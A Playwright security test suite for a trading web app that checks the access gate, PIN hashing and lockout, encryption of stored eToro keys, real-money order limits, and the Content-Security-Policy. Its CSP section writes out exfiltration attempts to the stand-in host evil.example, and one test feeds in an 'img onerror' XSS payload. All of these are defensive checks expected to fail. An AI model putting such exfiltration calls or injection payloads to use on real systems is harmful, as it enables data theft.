// Security test (19 Dec 2026), real page in a real browser, no network:
//  A) phone lock never opens on 404 / 5xx / no answer; app data has no public fallback; price socket uses a one-time ticket
//  B) PIN: PBKDF2 with a salt, old record upgraded, wrong-PIN brake
//  C) eToro keys: never plain text in storage, opened with the device key, and with the PIN when the lock has one
//  D) real-money limits and the confirm sheet; what is sent to the worker; stop-loss check after the fill
// Run: WOLF_TEST_DATA=<data> node -r ./_offline.js wsec_test.js ../../index.html
const {chromium}=require('playwright');const fs=require('fs');
(async()=>{let P=0,F=0;const ok=(c,m)=>{if(c)P++;else{F++;console.log('FAIL',m)}};
const H=fs.readFileSync(process.argv[2],'utf8');const b=await chromium.launch();const SRV='https://vps-ac631ce1.vps.ovh.net';
const J=(r,o,s=200)=>r.fulfill({status:s,contentType:'application/json',body:JSON.stringify(o),headers:{'access-control-allow-origin':'*','access-control-allow-headers':'*'}});
const open=async(ls={},routes=async()=>{},url='')=>{const ctx=await b.newContext({viewport:{width:390,height:900},serviceWorkers:'block'});const p=await ctx.newPage();p.errs=[];p.cspBad=[];p.on('pageerror',e=>p.errs.push(e.message));p.on('console',m=>{const t=m.text();if(/Content Security Policy|Refused to/i.test(t)&&!/evil\.example|unsafe-eval/.test(t))p.cspBad.push(t.slice(0,200))});p.on('dialog',d=>d.accept());
  await p.route(/\/wolf\/trade\/(index\.html)?(\?.*)?$/,r=>r.fulfill({body:H,contentType:'text/html'}));await routes(p);
  await p.addInitScript(o=>{if(sessionStorage.getItem('__seeded'))return;sessionStorage.setItem('__seeded','1');localStorage.setItem('wt_inst','1');localStorage.setItem('wt_gd','0');for(const k in o)localStorage.setItem(k,o[k])},ls);
  await p.goto('https://mandanamkl-eng.github.io/wolf/trade/'+url,{waitUntil:'domcontentloaded'});await p.waitForTimeout(1500);return p};
const locked=p=>p.evaluate(()=>document.documentElement.classList.contains('wg-lock'));

// ===== A) phone lock =====
let p=await open({},async p=>{await p.route(/\/gate\/me/,r=>r.fulfill({status:404,body:'not found',headers:{'access-control-allow-origin':'*'}}))});
ok(await locked(p)&&/Connect to the internet|Checking access/.test(await p.textContent('#wgate')),'A1 server answers 404, no key: stays LOCKED (was: opened)');await p.context().close();
p=await open({},async p=>{await p.route(/\/gate\/me/,r=>r.fulfill({status:500,body:'err',headers:{'access-control-allow-origin':'*'}}))});ok(await locked(p),'A2 server error 500: locked');await p.context().close();
p=await open({},async p=>{await p.route(/\/gate\/me/,r=>r.abort())});ok(await locked(p),'A3 server unreachable: locked');await p.context().close();
p=await open({},async p=>{await p.route(/\/gate\/me/,r=>J(r,{ok:false,why:'no access'},401))});ok(await locked(p)&&/Access code/.test(await p.textContent('#wgate')),'A4 clear "no access": code screen');await p.context().close();
p=await open({wt_dev:JSON.stringify({t:'K'.repeat(43),role:'user',ok:Date.now()-9*864e5})},async p=>{await p.route(/\/gate\/me/,r=>r.fulfill({status:404,body:'x',headers:{'access-control-allow-origin':'*'}}))});
ok(await locked(p),'A5 known phone, last OK check 9 days ago, server says 404: locked (was: opened)');await p.context().close();
// data: no public fallback
const seen=[];let mode='404';
p=await open({wt_dev:JSON.stringify({t:'K'.repeat(43),role:'user',ok:Date.now()})},async p=>{
  await p.route(u=>String(u).startsWith(SRV+'/data/'),r=>{seen.push({u:r.request().url(),a:r.request().headers().authorization||''});if(mode==='404')return r.fulfill({status:404,body:'not found',headers:{'access-control-allow-origin':'*'}});if(mode==='500')return r.fulfill({status:500,body:'x',headers:{'access-control-allow-origin':'*'}});if(mode==='down')return r.abort();return J(r,{at:'vault'})});
  await p.route(/github\.io\/wolf\/trade\/data\//,r=>{seen.push({u:r.request().url(),pub:1});return J(r,{at:'PUBLIC-OLD-COPY'})});
  await p.route(/\/gate\/ticket/,r=>mode==='t404'?r.fulfill({status:404,body:'x',headers:{'access-control-allow-origin':'*'}}):mode==='t500'?r.fulfill({status:500,body:'x',headers:{'access-control-allow-origin':'*'}}):J(r,{ok:true,ticket:'TICKET123',ttl:60}))});
ok(!(await locked(p)),'A6 approved phone opens');
const get=m=>{mode=m;seen.length=0;return p.evaluate(async()=>{try{const r=await fetch('data/zz_test.json?x=1',{cache:'no-store'});let t='';try{t=await r.text()}catch(e){}return {s:r.status,t}}catch(e){return {err:String(e.name||e)}}})};
let r=await get('404');ok(r.s===404&&!seen.some(x=>x.pub)&&!/PUBLIC/.test(r.t||''),'A7 data server says 404: the app gets 404, the old public copy is NOT used: '+JSON.stringify(r));
ok(seen.length===1&&seen[0].u===SRV+'/data/trade/zz_test.json'&&seen[0].a==='Bearer '+'K'.repeat(43),'A7 key in the header, not in the address: '+JSON.stringify(seen[0]));
r=await get('500');ok(r.s===500&&!seen.some(x=>x.pub),'A8 data server error: no public fallback');
r=await get('down');ok(r.err&&!seen.some(x=>x.pub),'A9 data server unreachable: the request fails, no public fallback: '+JSON.stringify(r));
r=await get('ok');ok(r.s===200&&/vault/.test(r.t),'A10 normal answer passes');
mode='ok';ok(await p.evaluate(()=>WG.wsq())==='?t=TICKET123','A11 price socket address carries a one-time ticket');
mode='t404';ok(await p.evaluate(()=>WG.wsq())==='?k='+'K'.repeat(43),'A12 old server without tickets: old form still works');
mode='t500';ok(await p.evaluate(()=>WG.wsq())==='','A13 ticket error: no key in the address');
await p.context().close();

// ===== B) PIN =====
const legacyHash=await (async()=>{const c=require('crypto');return c.createHash('sha256').update('wolf|4321').digest('base64')})();
p=await open({wt_lock:JSON.stringify({id:'',pin:legacyHash}),wt_unl_skip:'1'});
await p.waitForTimeout(2500);
let lk=await p.evaluate(()=>JSON.parse(localStorage.getItem('wt_lock')));
ok(lk&&!lk.pin&&lk.pk&&lk.pk.v===2&&lk.pk.i===600000&&atob(lk.pk.s).length===16&&lk.pk.h.length===44,'B1 old SHA-256 PIN record upgraded to PBKDF2 (600,000 rounds, 16-byte salt) without asking: '+JSON.stringify(lk).slice(0,90));
ok(await p.$('#wtLock')!==null,'B2 lock screen shown');
await p.fill('#lkP','1111');await p.click('#lkG');await p.waitForTimeout(1200);ok(/Wrong PIN/.test(await p.textContent('#lkM'))&&await p.$('#wtLock')!==null,'B3 wrong PIN refused: '+await p.textContent('#lkM'));
await p.fill('#lkP','4321');await p.click('#lkG');await p.waitForTimeout(1500);ok(await p.$('#wtLock')===null,'B4 right PIN (set before the upgrade) opens');
const pk2=await p.evaluate(async()=>{const a=await WSEC.pinMake('2468'),b=await WSEC.pinMake('2468');return [a,b]});ok(pk2[0].s!==pk2[1].s&&pk2[0].h!==pk2[1].h,'B5 same PIN twice = different salt and different record');
const thr=await p.evaluate(async()=>{localStorage.setItem('wt_lock',JSON.stringify({id:'',pk:await WSEC.pinMake('2468')}));const out=[];for(let i=0;i<6;i++){const r=await WSEC.pinTry('0000');out.push(r.msg)}const good=await WSEC.pinTry('2468');return {out,good,wait:WSEC.pinWait()}});
ok(/4 more tries/.test(thr.out[0])&&/Too many wrong PINs/.test(thr.out[4])&&/Too many/.test(thr.out[5])&&!thr.good.ok&&thr.wait>4*60000&&thr.wait<=5*60000,'B6 5 wrong PINs = 5 minute wait, even the right PIN waits: '+thr.out[4]+' | wait '+Math.round(thr.wait/1000)+'s');
const thr2=await p.evaluate(async()=>{const f=JSON.parse(localStorage.getItem('wt_lockf'));f.until=Date.now()-1;localStorage.setItem('wt_lockf',JSON.stringify(f));const w=await WSEC.pinTry('0000');const wait=WSEC.pinWait();f.until=Date.now()-1;f.n=6;localStorage.setItem('wt_lockf',JSON.stringify(f));const g=await WSEC.pinTry('2468');return {w:w.msg,wait,g:g.ok,left:localStorage.getItem('wt_lockf')}});
ok(thr2.wait>9*60000&&thr2.g&&thr2.left===null,'B7 next wrong PIN after the wait = 10 minutes; the right PIN after the wait opens and clears the count: '+Math.round(thr2.wait/60000)+' min');
await p.context().close();

// ===== C) eToro keys at rest =====
p=await open({wt_etoro:JSON.stringify({api:'GOODAPI-SECRET',usr:'USERKEY-SECRET',env:'demo'})});
let k=await p.evaluate(async()=>{const k0=ETK();await WSEC.ready;return {k0:!!(k0&&k0.api),raw:localStorage.getItem('wt_etoro'),k:ETK(),st:WSEC.state()}});
ok(k.k0&&k.k.api==='GOODAPI-SECRET'&&k.st==='open','C1 old plain keys still work at once');
ok(!/GOODAPI|USERKEY/.test(k.raw)&&JSON.parse(k.raw).v===2&&JSON.parse(k.raw).ct&&JSON.parse(k.raw).dk===1,'C2 storage no longer holds the keys in plain text: '+k.raw.slice(0,80));
ok(await p.evaluate(async()=>{const db=await new Promise(r=>{const q=indexedDB.open('wolf-sec');q.onsuccess=()=>r(q.result)});const key=await new Promise(r=>{const q=db.transaction('k').objectStore('k').get('dk');q.onsuccess=()=>r(q.result)});let exp='no';try{await crypto.subtle.exportKey('raw',key);exp='yes'}catch(e){}return key instanceof CryptoKey&&key.extractable===false&&exp==='no'}),'C3 the device key cannot be exported');
await p.reload({waitUntil:'domcontentloaded'});await p.waitForTimeout(1200);
k=await p.evaluate(async()=>{await WSEC.ready;return {k:ETK(),st:WSEC.state()}});ok(k.st==='open'&&k.k.api==='GOODAPI-SECRET'&&k.k.usr==='USERKEY-SECRET','C4 after a reload the keys open again by themselves (no PIN set)');
// a copy of the storage on another device (no device key) is useless
const raw=await p.evaluate(()=>localStorage.getItem('wt_etoro'));
let p2=await open({wt_etoro:raw});k=await p2.evaluate(async()=>{await WSEC.ready;let e='';try{await WSEC.keys()}catch(x){e=x.wsec}return {st:WSEC.state(),k:ETK(),e}});
ok(k.st==='lost'&&k.k&&k.k.locked&&!k.k.api&&k.e==='lost','C5 the stored record copied to another browser cannot be opened: '+k.st);await p2.context().close();
// with a PIN on the app lock: the keys also need the PIN
await p.evaluate(async()=>{localStorage.setItem('wt_lock',JSON.stringify({id:'',pk:await WSEC.pinMake('135790')}));sessionStorage.setItem('wt_unl',String(Date.now()))});
k=await p.evaluate(()=>JSON.parse(localStorage.getItem('wt_etoro')));ok(k.pin&&k.pin.s&&k.dk===1,'C6 setting a PIN adds the PIN layer to the saved keys');
await p.reload({waitUntil:'domcontentloaded'});await p.waitForTimeout(1200);
k=await p.evaluate(async()=>{await WSEC.ready;let e='';try{await WSEC.keys()}catch(x){e=x.wsec}return {st:WSEC.state(),k:ETK(),e,sheet:!!document.getElementById('wsPin')}});
ok(k.st==='locked'&&k.k.locked&&k.k.env==='demo'&&!k.k.api&&k.e==='locked'&&!k.sheet,'C7 new session: keys are LOCKED; a background call gets nothing and shows no PIN box');
// a tap of the user asks for the PIN; wrong PIN stays locked; right PIN opens
await p.evaluate(()=>{const bt=document.createElement('button');bt.id='tapper';bt.textContent='x';bt.style.cssText='position:fixed;top:0;left:0;z-index:99999999';bt.onclick=()=>{window.__kp=WSEC.keys().then(k=>({api:k.api}),e=>({err:e.wsec}))};document.body.appendChild(bt)});
await p.click('#tapper');await p.waitForSelector('#wsPin');await p.fill('#wsP','000000');await p.click('#wsOk');await p.waitForTimeout(1200);
ok(/Wrong PIN/.test(await p.textContent('#wsM'))&&await p.evaluate(()=>WSEC.state())==='locked','C8 wrong PIN: still locked');
await p.fill('#wsP','135790');await p.click('#wsOk');await p.waitForTimeout(1500);
ok((await p.evaluate(()=>window.__kp)).api==='GOODAPI-SECRET'&&await p.$('#wsPin')===null&&await p.evaluate(()=>WSEC.state())==='open','C9 right PIN opens the keys for this session');
// disconnect removes everything; a late background write cannot bring old keys back
ok(await p.evaluate(async()=>{WSEC.keysDrop();await new Promise(r=>setTimeout(r,300));return localStorage.getItem('wt_etoro')===null&&ETK()===null}),'C10 disconnect removes the keys');
ok(await p.evaluate(async()=>{localStorage.setItem('wt_etoro',JSON.stringify({api:'A1',usr:'U1',env:'demo'}));const a=ETK().api;localStorage.removeItem('wt_etoro');await new Promise(r=>setTimeout(r,500));return a==='A1'&&ETK()===null&&localStorage.getItem('wt_etoro')===null}),'C11 keys removed while they were being encrypted are not written back');
await p.context().close();

// ===== D) real-money limits, confirm sheet, what is sent =====
const sent=[];let reply=null,pf={ok:true,status:200,data:{clientPortfolio:{positions:[]}}};
const M4T={open:{ZZT:{kind:'stocks',sig_d:'2026-12-08',px:100,stop:85}},closed:[],wk:{},intense:{open:null},start:'2026-12-08',mkt:{ok:true}};
p=await open({wt_cur:'$',wt_budget:JSON.stringify({amt:2000,pct:0.1}),wt_broker:'etoro',wt_etoro:JSON.stringify({api:'A',usr:'U',env:'real'}),wt_eti:JSON.stringify({OWN:4242}),wt_todo:'1',wt_rad:'1'},async p=>{
  await p.route(/data\/px\.json/,r=>r.fulfill({contentType:'application/json',body:JSON.stringify({at:'2099-01-01T00:00:00Z',ses:'reg',px:{ZZT:100}})}));
  await p.route(/data\/m4\.json/,r=>r.fulfill({contentType:'application/json',body:JSON.stringify(M4T)}));
  await p.route(/wolf-push.*\/etoro$/,r=>{const q=JSON.parse(r.request().postData());sent.push(q);
  if(q.op==='find')return J(r,{ok:true,status:200,data:{results:[{symbol:'ZZT',instrumentId:4242}]}});
  if(q.op==='buy')return J(r,reply||{ok:true,status:200,data:{orderId:900}});
  if(q.op==='order')return J(r,{ok:true,status:200,data:{status:{id:3},positionExecutions:[{positionId:77,openingData:{units:1.5,avgPrice:101}}]}});
  if(q.op==='portfolio')return J(r,pf);return J(r,{ok:true,status:200,data:{}})})});
const cc=o=>p.evaluate(o=>{const r=WSEC.capCheck(o);return r},o);
let c=await cc({env:'real',usd:200,stop:95,budget:{amt:2000,pct:0.1},cur:'$'});ok(c.ok&&!c.retype,'D1 usual amount with a stop: plain confirm');
c=await cc({env:'real',usd:350,stop:95,budget:{amt:2000,pct:0.1},cur:'$'});ok(c.ok&&c.retype&&/usual amount/.test(c.why[0]),'D2 more than 1.5x the usual amount: type the amount again');
c=await cc({env:'real',usd:200,stop:null,budget:{amt:2000,pct:0.1},cur:'$'});ok(c.ok&&c.retype&&/NO stop-loss/.test(c.why[0]),'D3 no stop-loss: type the amount again');
c=await cc({env:'real',usd:1000,stop:95,budget:{amt:2000,pct:0.1},cur:'$'});ok(!c.ok&&/above your limit of \$400/.test(c.msg),'D4 one zero too many (1000 instead of 100): blocked at 20% of the budget: '+c.msg);
c=await cc({env:'real',usd:600,stop:95,budget:null,cur:'kr'});ok(!c.ok&&/\$500/.test(c.msg),'D5 no dollar budget: default limit $500');
c=await cc({env:'demo',usd:5000,stop:null,budget:{amt:2000,pct:0.1},cur:'$'});ok(c.ok&&!c.retype,'D6 practice money is not limited');
ok(await p.evaluate(()=>{WSEC.capNote(400);WSEC.capNote(300);const a=WSEC.capCheck({env:'real',usd:200,stop:95,budget:{amt:2000,pct:0.1},cur:'$'});const d=WSEC.capDay();localStorage.setItem('wt_etday',JSON.stringify({d:'2020-01-01',usd:9999,n:9}));const b=WSEC.capCheck({env:'real',usd:200,stop:95,budget:{amt:2000,pct:0.1},cur:'$'});return !a.ok&&/for one day/.test(a.msg)&&d.usd===700&&d.n===2&&b.ok}),'D7 day total: 700 bought + 200 would pass 800 = blocked; a new day starts at zero');
ok(await p.evaluate(()=>{WSEC.capSet(1500);const L=WSEC.capLimits({budget:{amt:2000,pct:0.1},cur:'$'});WSEC.capSet(0);return L.order===1500&&L.day===3000&&WSEC.capLimits({budget:{amt:2000,pct:0.1},cur:'$'}).order===400}),'D8 the person can set an own limit');
// the confirm sheet itself: with a stop it shows the stop; "Buy" resolves true, "Cancel" false
const cf=await p.evaluate(async()=>{const pr=WSEC.confirmReal({t:'ZZT',usd:150,stop:85,retype:false,why:[]});const tx=document.getElementById('wsReal').textContent,inp=!!document.getElementById('wsA');document.getElementById('wsGo').click();const a=await pr;
  const pr2=WSEC.confirmReal({t:'<img src=x onerror=window.__x=1>',usd:150,stop:null,retype:true,why:['w']});const h=document.getElementById('wsReal').innerHTML;document.getElementById('wsNo').click();return {tx,inp,a,b:await pr2,inj:/<img/.test(h)||!!window.__x}});
ok(/REAL MONEY/.test(cf.tx)&&/\$150/.test(cf.tx)&&/85 \(sent with the order\)/.test(cf.tx)&&!cf.inp&&cf.a===true&&cf.b===false&&!cf.inj,'D8b confirm sheet: shows the stop, plain confirm for a usual amount, cancel = no, text is escaped');
// full flow on the buy sheet, REAL money (test keys, fake eToro). A trade WITHOUT a stop; usual amount = 10% of 2000 = $200; limit = $400.
await p.evaluate(()=>{localStorage.removeItem('wt_etday');const m=sheet('<label>Amount<input id="mtA" value="100"></label>');etBuyUI(m,'own|ZZT|1',100)});
const amt=async a=>{await p.evaluate(()=>document.querySelectorAll('#wsReal').forEach(x=>x.remove()));await p.fill('#mtA',a);await p.dispatchEvent('#mtA','input');await p.waitForTimeout(100)};
const hasBtn=await p.$('#etB')!==null;ok(hasBtn,'D9 eToro buy button on the sheet');
if(hasBtn){
  await amt('5000');sent.length=0;await p.click('#etB');await p.waitForTimeout(300);ok(/above your limit/.test(await p.textContent('#etBM'))&&await p.$('#wsReal')===null&&!sent.some(x=>x.op==='buy'),'D10 5000 typed by mistake: blocked on the phone, nothing sent: '+(await p.textContent('#etBM')).slice(0,70));
  await amt('100');sent.length=0;await p.click('#etB');await p.waitForSelector('#wsReal',{timeout:5000}).catch(async()=>console.log('no confirm sheet: '+await p.textContent('#etBM')));const tx=await p.textContent('#wsReal');
  ok(/REAL MONEY/.test(tx)&&/\$100/.test(tx)&&/NONE/.test(tx)&&/NO stop-loss/.test(tx)&&await p.$('#wsA')!==null,'D11 confirm sheet shows account, amount, "stop-loss NONE" and asks to type the amount: '+tx.slice(0,140));
  await p.click('#wsGo');await p.waitForTimeout(200);ok(await p.$('#wsReal')!==null&&/does not match/.test(await p.textContent('#wsE'))&&!sent.some(x=>x.op==='buy'),'D12 amount not typed: nothing sent');
  await p.fill('#wsA','1000');await p.click('#wsGo');await p.waitForTimeout(200);ok(await p.$('#wsReal')!==null&&!sent.some(x=>x.op==='buy'),'D13 wrong amount typed: nothing sent');
  await p.click('#wsNo');await p.waitForTimeout(200);ok(await p.$('#wsReal')===null&&!sent.some(x=>x.op==='buy'),'D14 cancel: nothing sent');
  await p.click('#etB');await p.waitForSelector('#wsReal');await p.fill('#wsA','100');await p.click('#wsGo');await p.waitForTimeout(2500);
  const by=sent.find(x=>x.op==='buy');ok(by&&by.env==='real'&&by.args.amount===100&&by.args.confirmAmount===100&&by.args.noStopOk===true&&!by.args.stopLossRate&&'dk' in by,'D15 after typing the amount: order sent with the confirmed amount and the confirmed "no stop": '+JSON.stringify(by&&by.args)+' | '+await p.textContent('#etBM').catch(()=>''));
  ok(await p.evaluate(()=>WSEC.capDay().usd)===100,'D16 the order counts toward the day total');
  ok(await p.evaluate(()=>{const r=localStorage.getItem('wt_etoro');return !/"api"/.test(r)&&JSON.parse(r).v===2}),'D16b the keys the page started with are encrypted in storage by now');
  // with Face ID on the app lock, a real-money buy asks for it first; when it does not confirm, the sheet says so
  await p.evaluate(async()=>{const s=document.getElementById('sheet');if(s)s.remove();localStorage.removeItem('wt_etlk');sessionStorage.removeItem('wt_etrid');const P=__wt.POS;for(const k in P)delete P[k];
    localStorage.setItem('wt_lock',JSON.stringify({id:'AAAA',pk:await WSEC.pinMake('135790')}));sessionStorage.setItem('wt_unl',String(Date.now()));window.__fid=0;window.__fidOk=true;
    Object.defineProperty(navigator,'credentials',{value:{get:async()=>{window.__fid++;if(!window.__fidOk)throw new Error('NotAllowedError');return {}}},configurable:true});
    const m=sheet('<label>Amount<input id="mtA" value="100"></label>');etBuyUI(m,'own|ZZT|2',100)});
  await p.click('#etB');await p.waitForSelector('#wsReal');ok(await p.evaluate(()=>window.__fid)===1&&!/did not confirm/.test(await p.textContent('#wsReal')),'D16c real-money buy asks for Face ID first');await p.click('#wsNo');
  await p.evaluate(()=>{window.__fidOk=false});await p.click('#etB');await p.waitForSelector('#wsReal');ok(/Face ID \/ Touch ID did not confirm/.test(await p.textContent('#wsReal'))&&await p.$('#wsA')!==null,'D16d Face ID did not confirm: the amount must be typed');await p.click('#wsNo');
  await p.evaluate(()=>{localStorage.removeItem('wt_lock');return WSEC.pinOff()});
}
// stop-loss check after the fill
const so=async pos=>{pf={ok:true,status:200,data:{clientPortfolio:{positions:pos}}};return p.evaluate(()=>__wt.etStopOk(77,95))};
ok(await so([{positionID:77,stopLossRate:95.2}])===true,'D17 eToro shows the stop on the position: confirmed');
ok(await so([{positionID:77,stopLossRate:0,isNoStopLoss:true}])===false&&await so([{positionID:77,stopLossRate:60}])===false,'D18 eToro shows no stop (or a different one): NOT confirmed');
ok(await so([{positionID:77}])===null&&await so([])===null,'D19 stop cannot be read: unknown, never "confirmed"');
pf={ok:false,status:500,data:{}};ok(await p.evaluate(()=>__wt.etStopOk(77,95))===null,'D20 eToro error: unknown');
// ===== E) Content-Security-Policy: the page may only talk to its own servers =====
const csp=await p.evaluate(async()=>{const out={meta:!!document.querySelector('meta[http-equiv="Content-Security-Policy"]')};try{await fetch('https://evil.example/steal?k=1',{mode:'no-cors'});out.fetch='sent'}catch(e){out.fetch='blocked'}
  out.script=await new Promise(res=>{const s=document.createElement('script');s.src='https://evil.example/x.js';s.onerror=()=>res('blocked');s.onload=()=>res('loaded');document.head.appendChild(s);setTimeout(()=>res('timeout'),1500)});
  out.img=await new Promise(res=>{const i=new Image();i.onerror=()=>res('blocked');i.onload=()=>res('loaded');i.src='https://evil.example/p.png?d=secret';setTimeout(()=>res('timeout'),1500)});
  try{out.ev=eval('1+1')===2?'ran':'?'}catch(e){out.ev='blocked'}return out});
ok(csp.meta&&csp.fetch==='blocked'&&csp.script==='blocked'&&csp.img==='blocked'&&csp.ev==='blocked','E1 a foreign address cannot be called, no foreign script or image loads, eval is off: '+JSON.stringify(csp));
ok(p.cspBad.length===0,'E2 the app itself breaks no rule of the policy: '+p.cspBad.slice(0,3).join(' | '));
ok(p.errs.length===0,'no page errors: '+p.errs.slice(0,3).join(' | '));
await p.context().close();await b.close();
console.log(`security (gate, PIN, keys, limits): ${P} passed, ${F} failed`);process.exit(F?1:0)})().catch(e=>{console.log('ERROR',e);process.exit(1)});
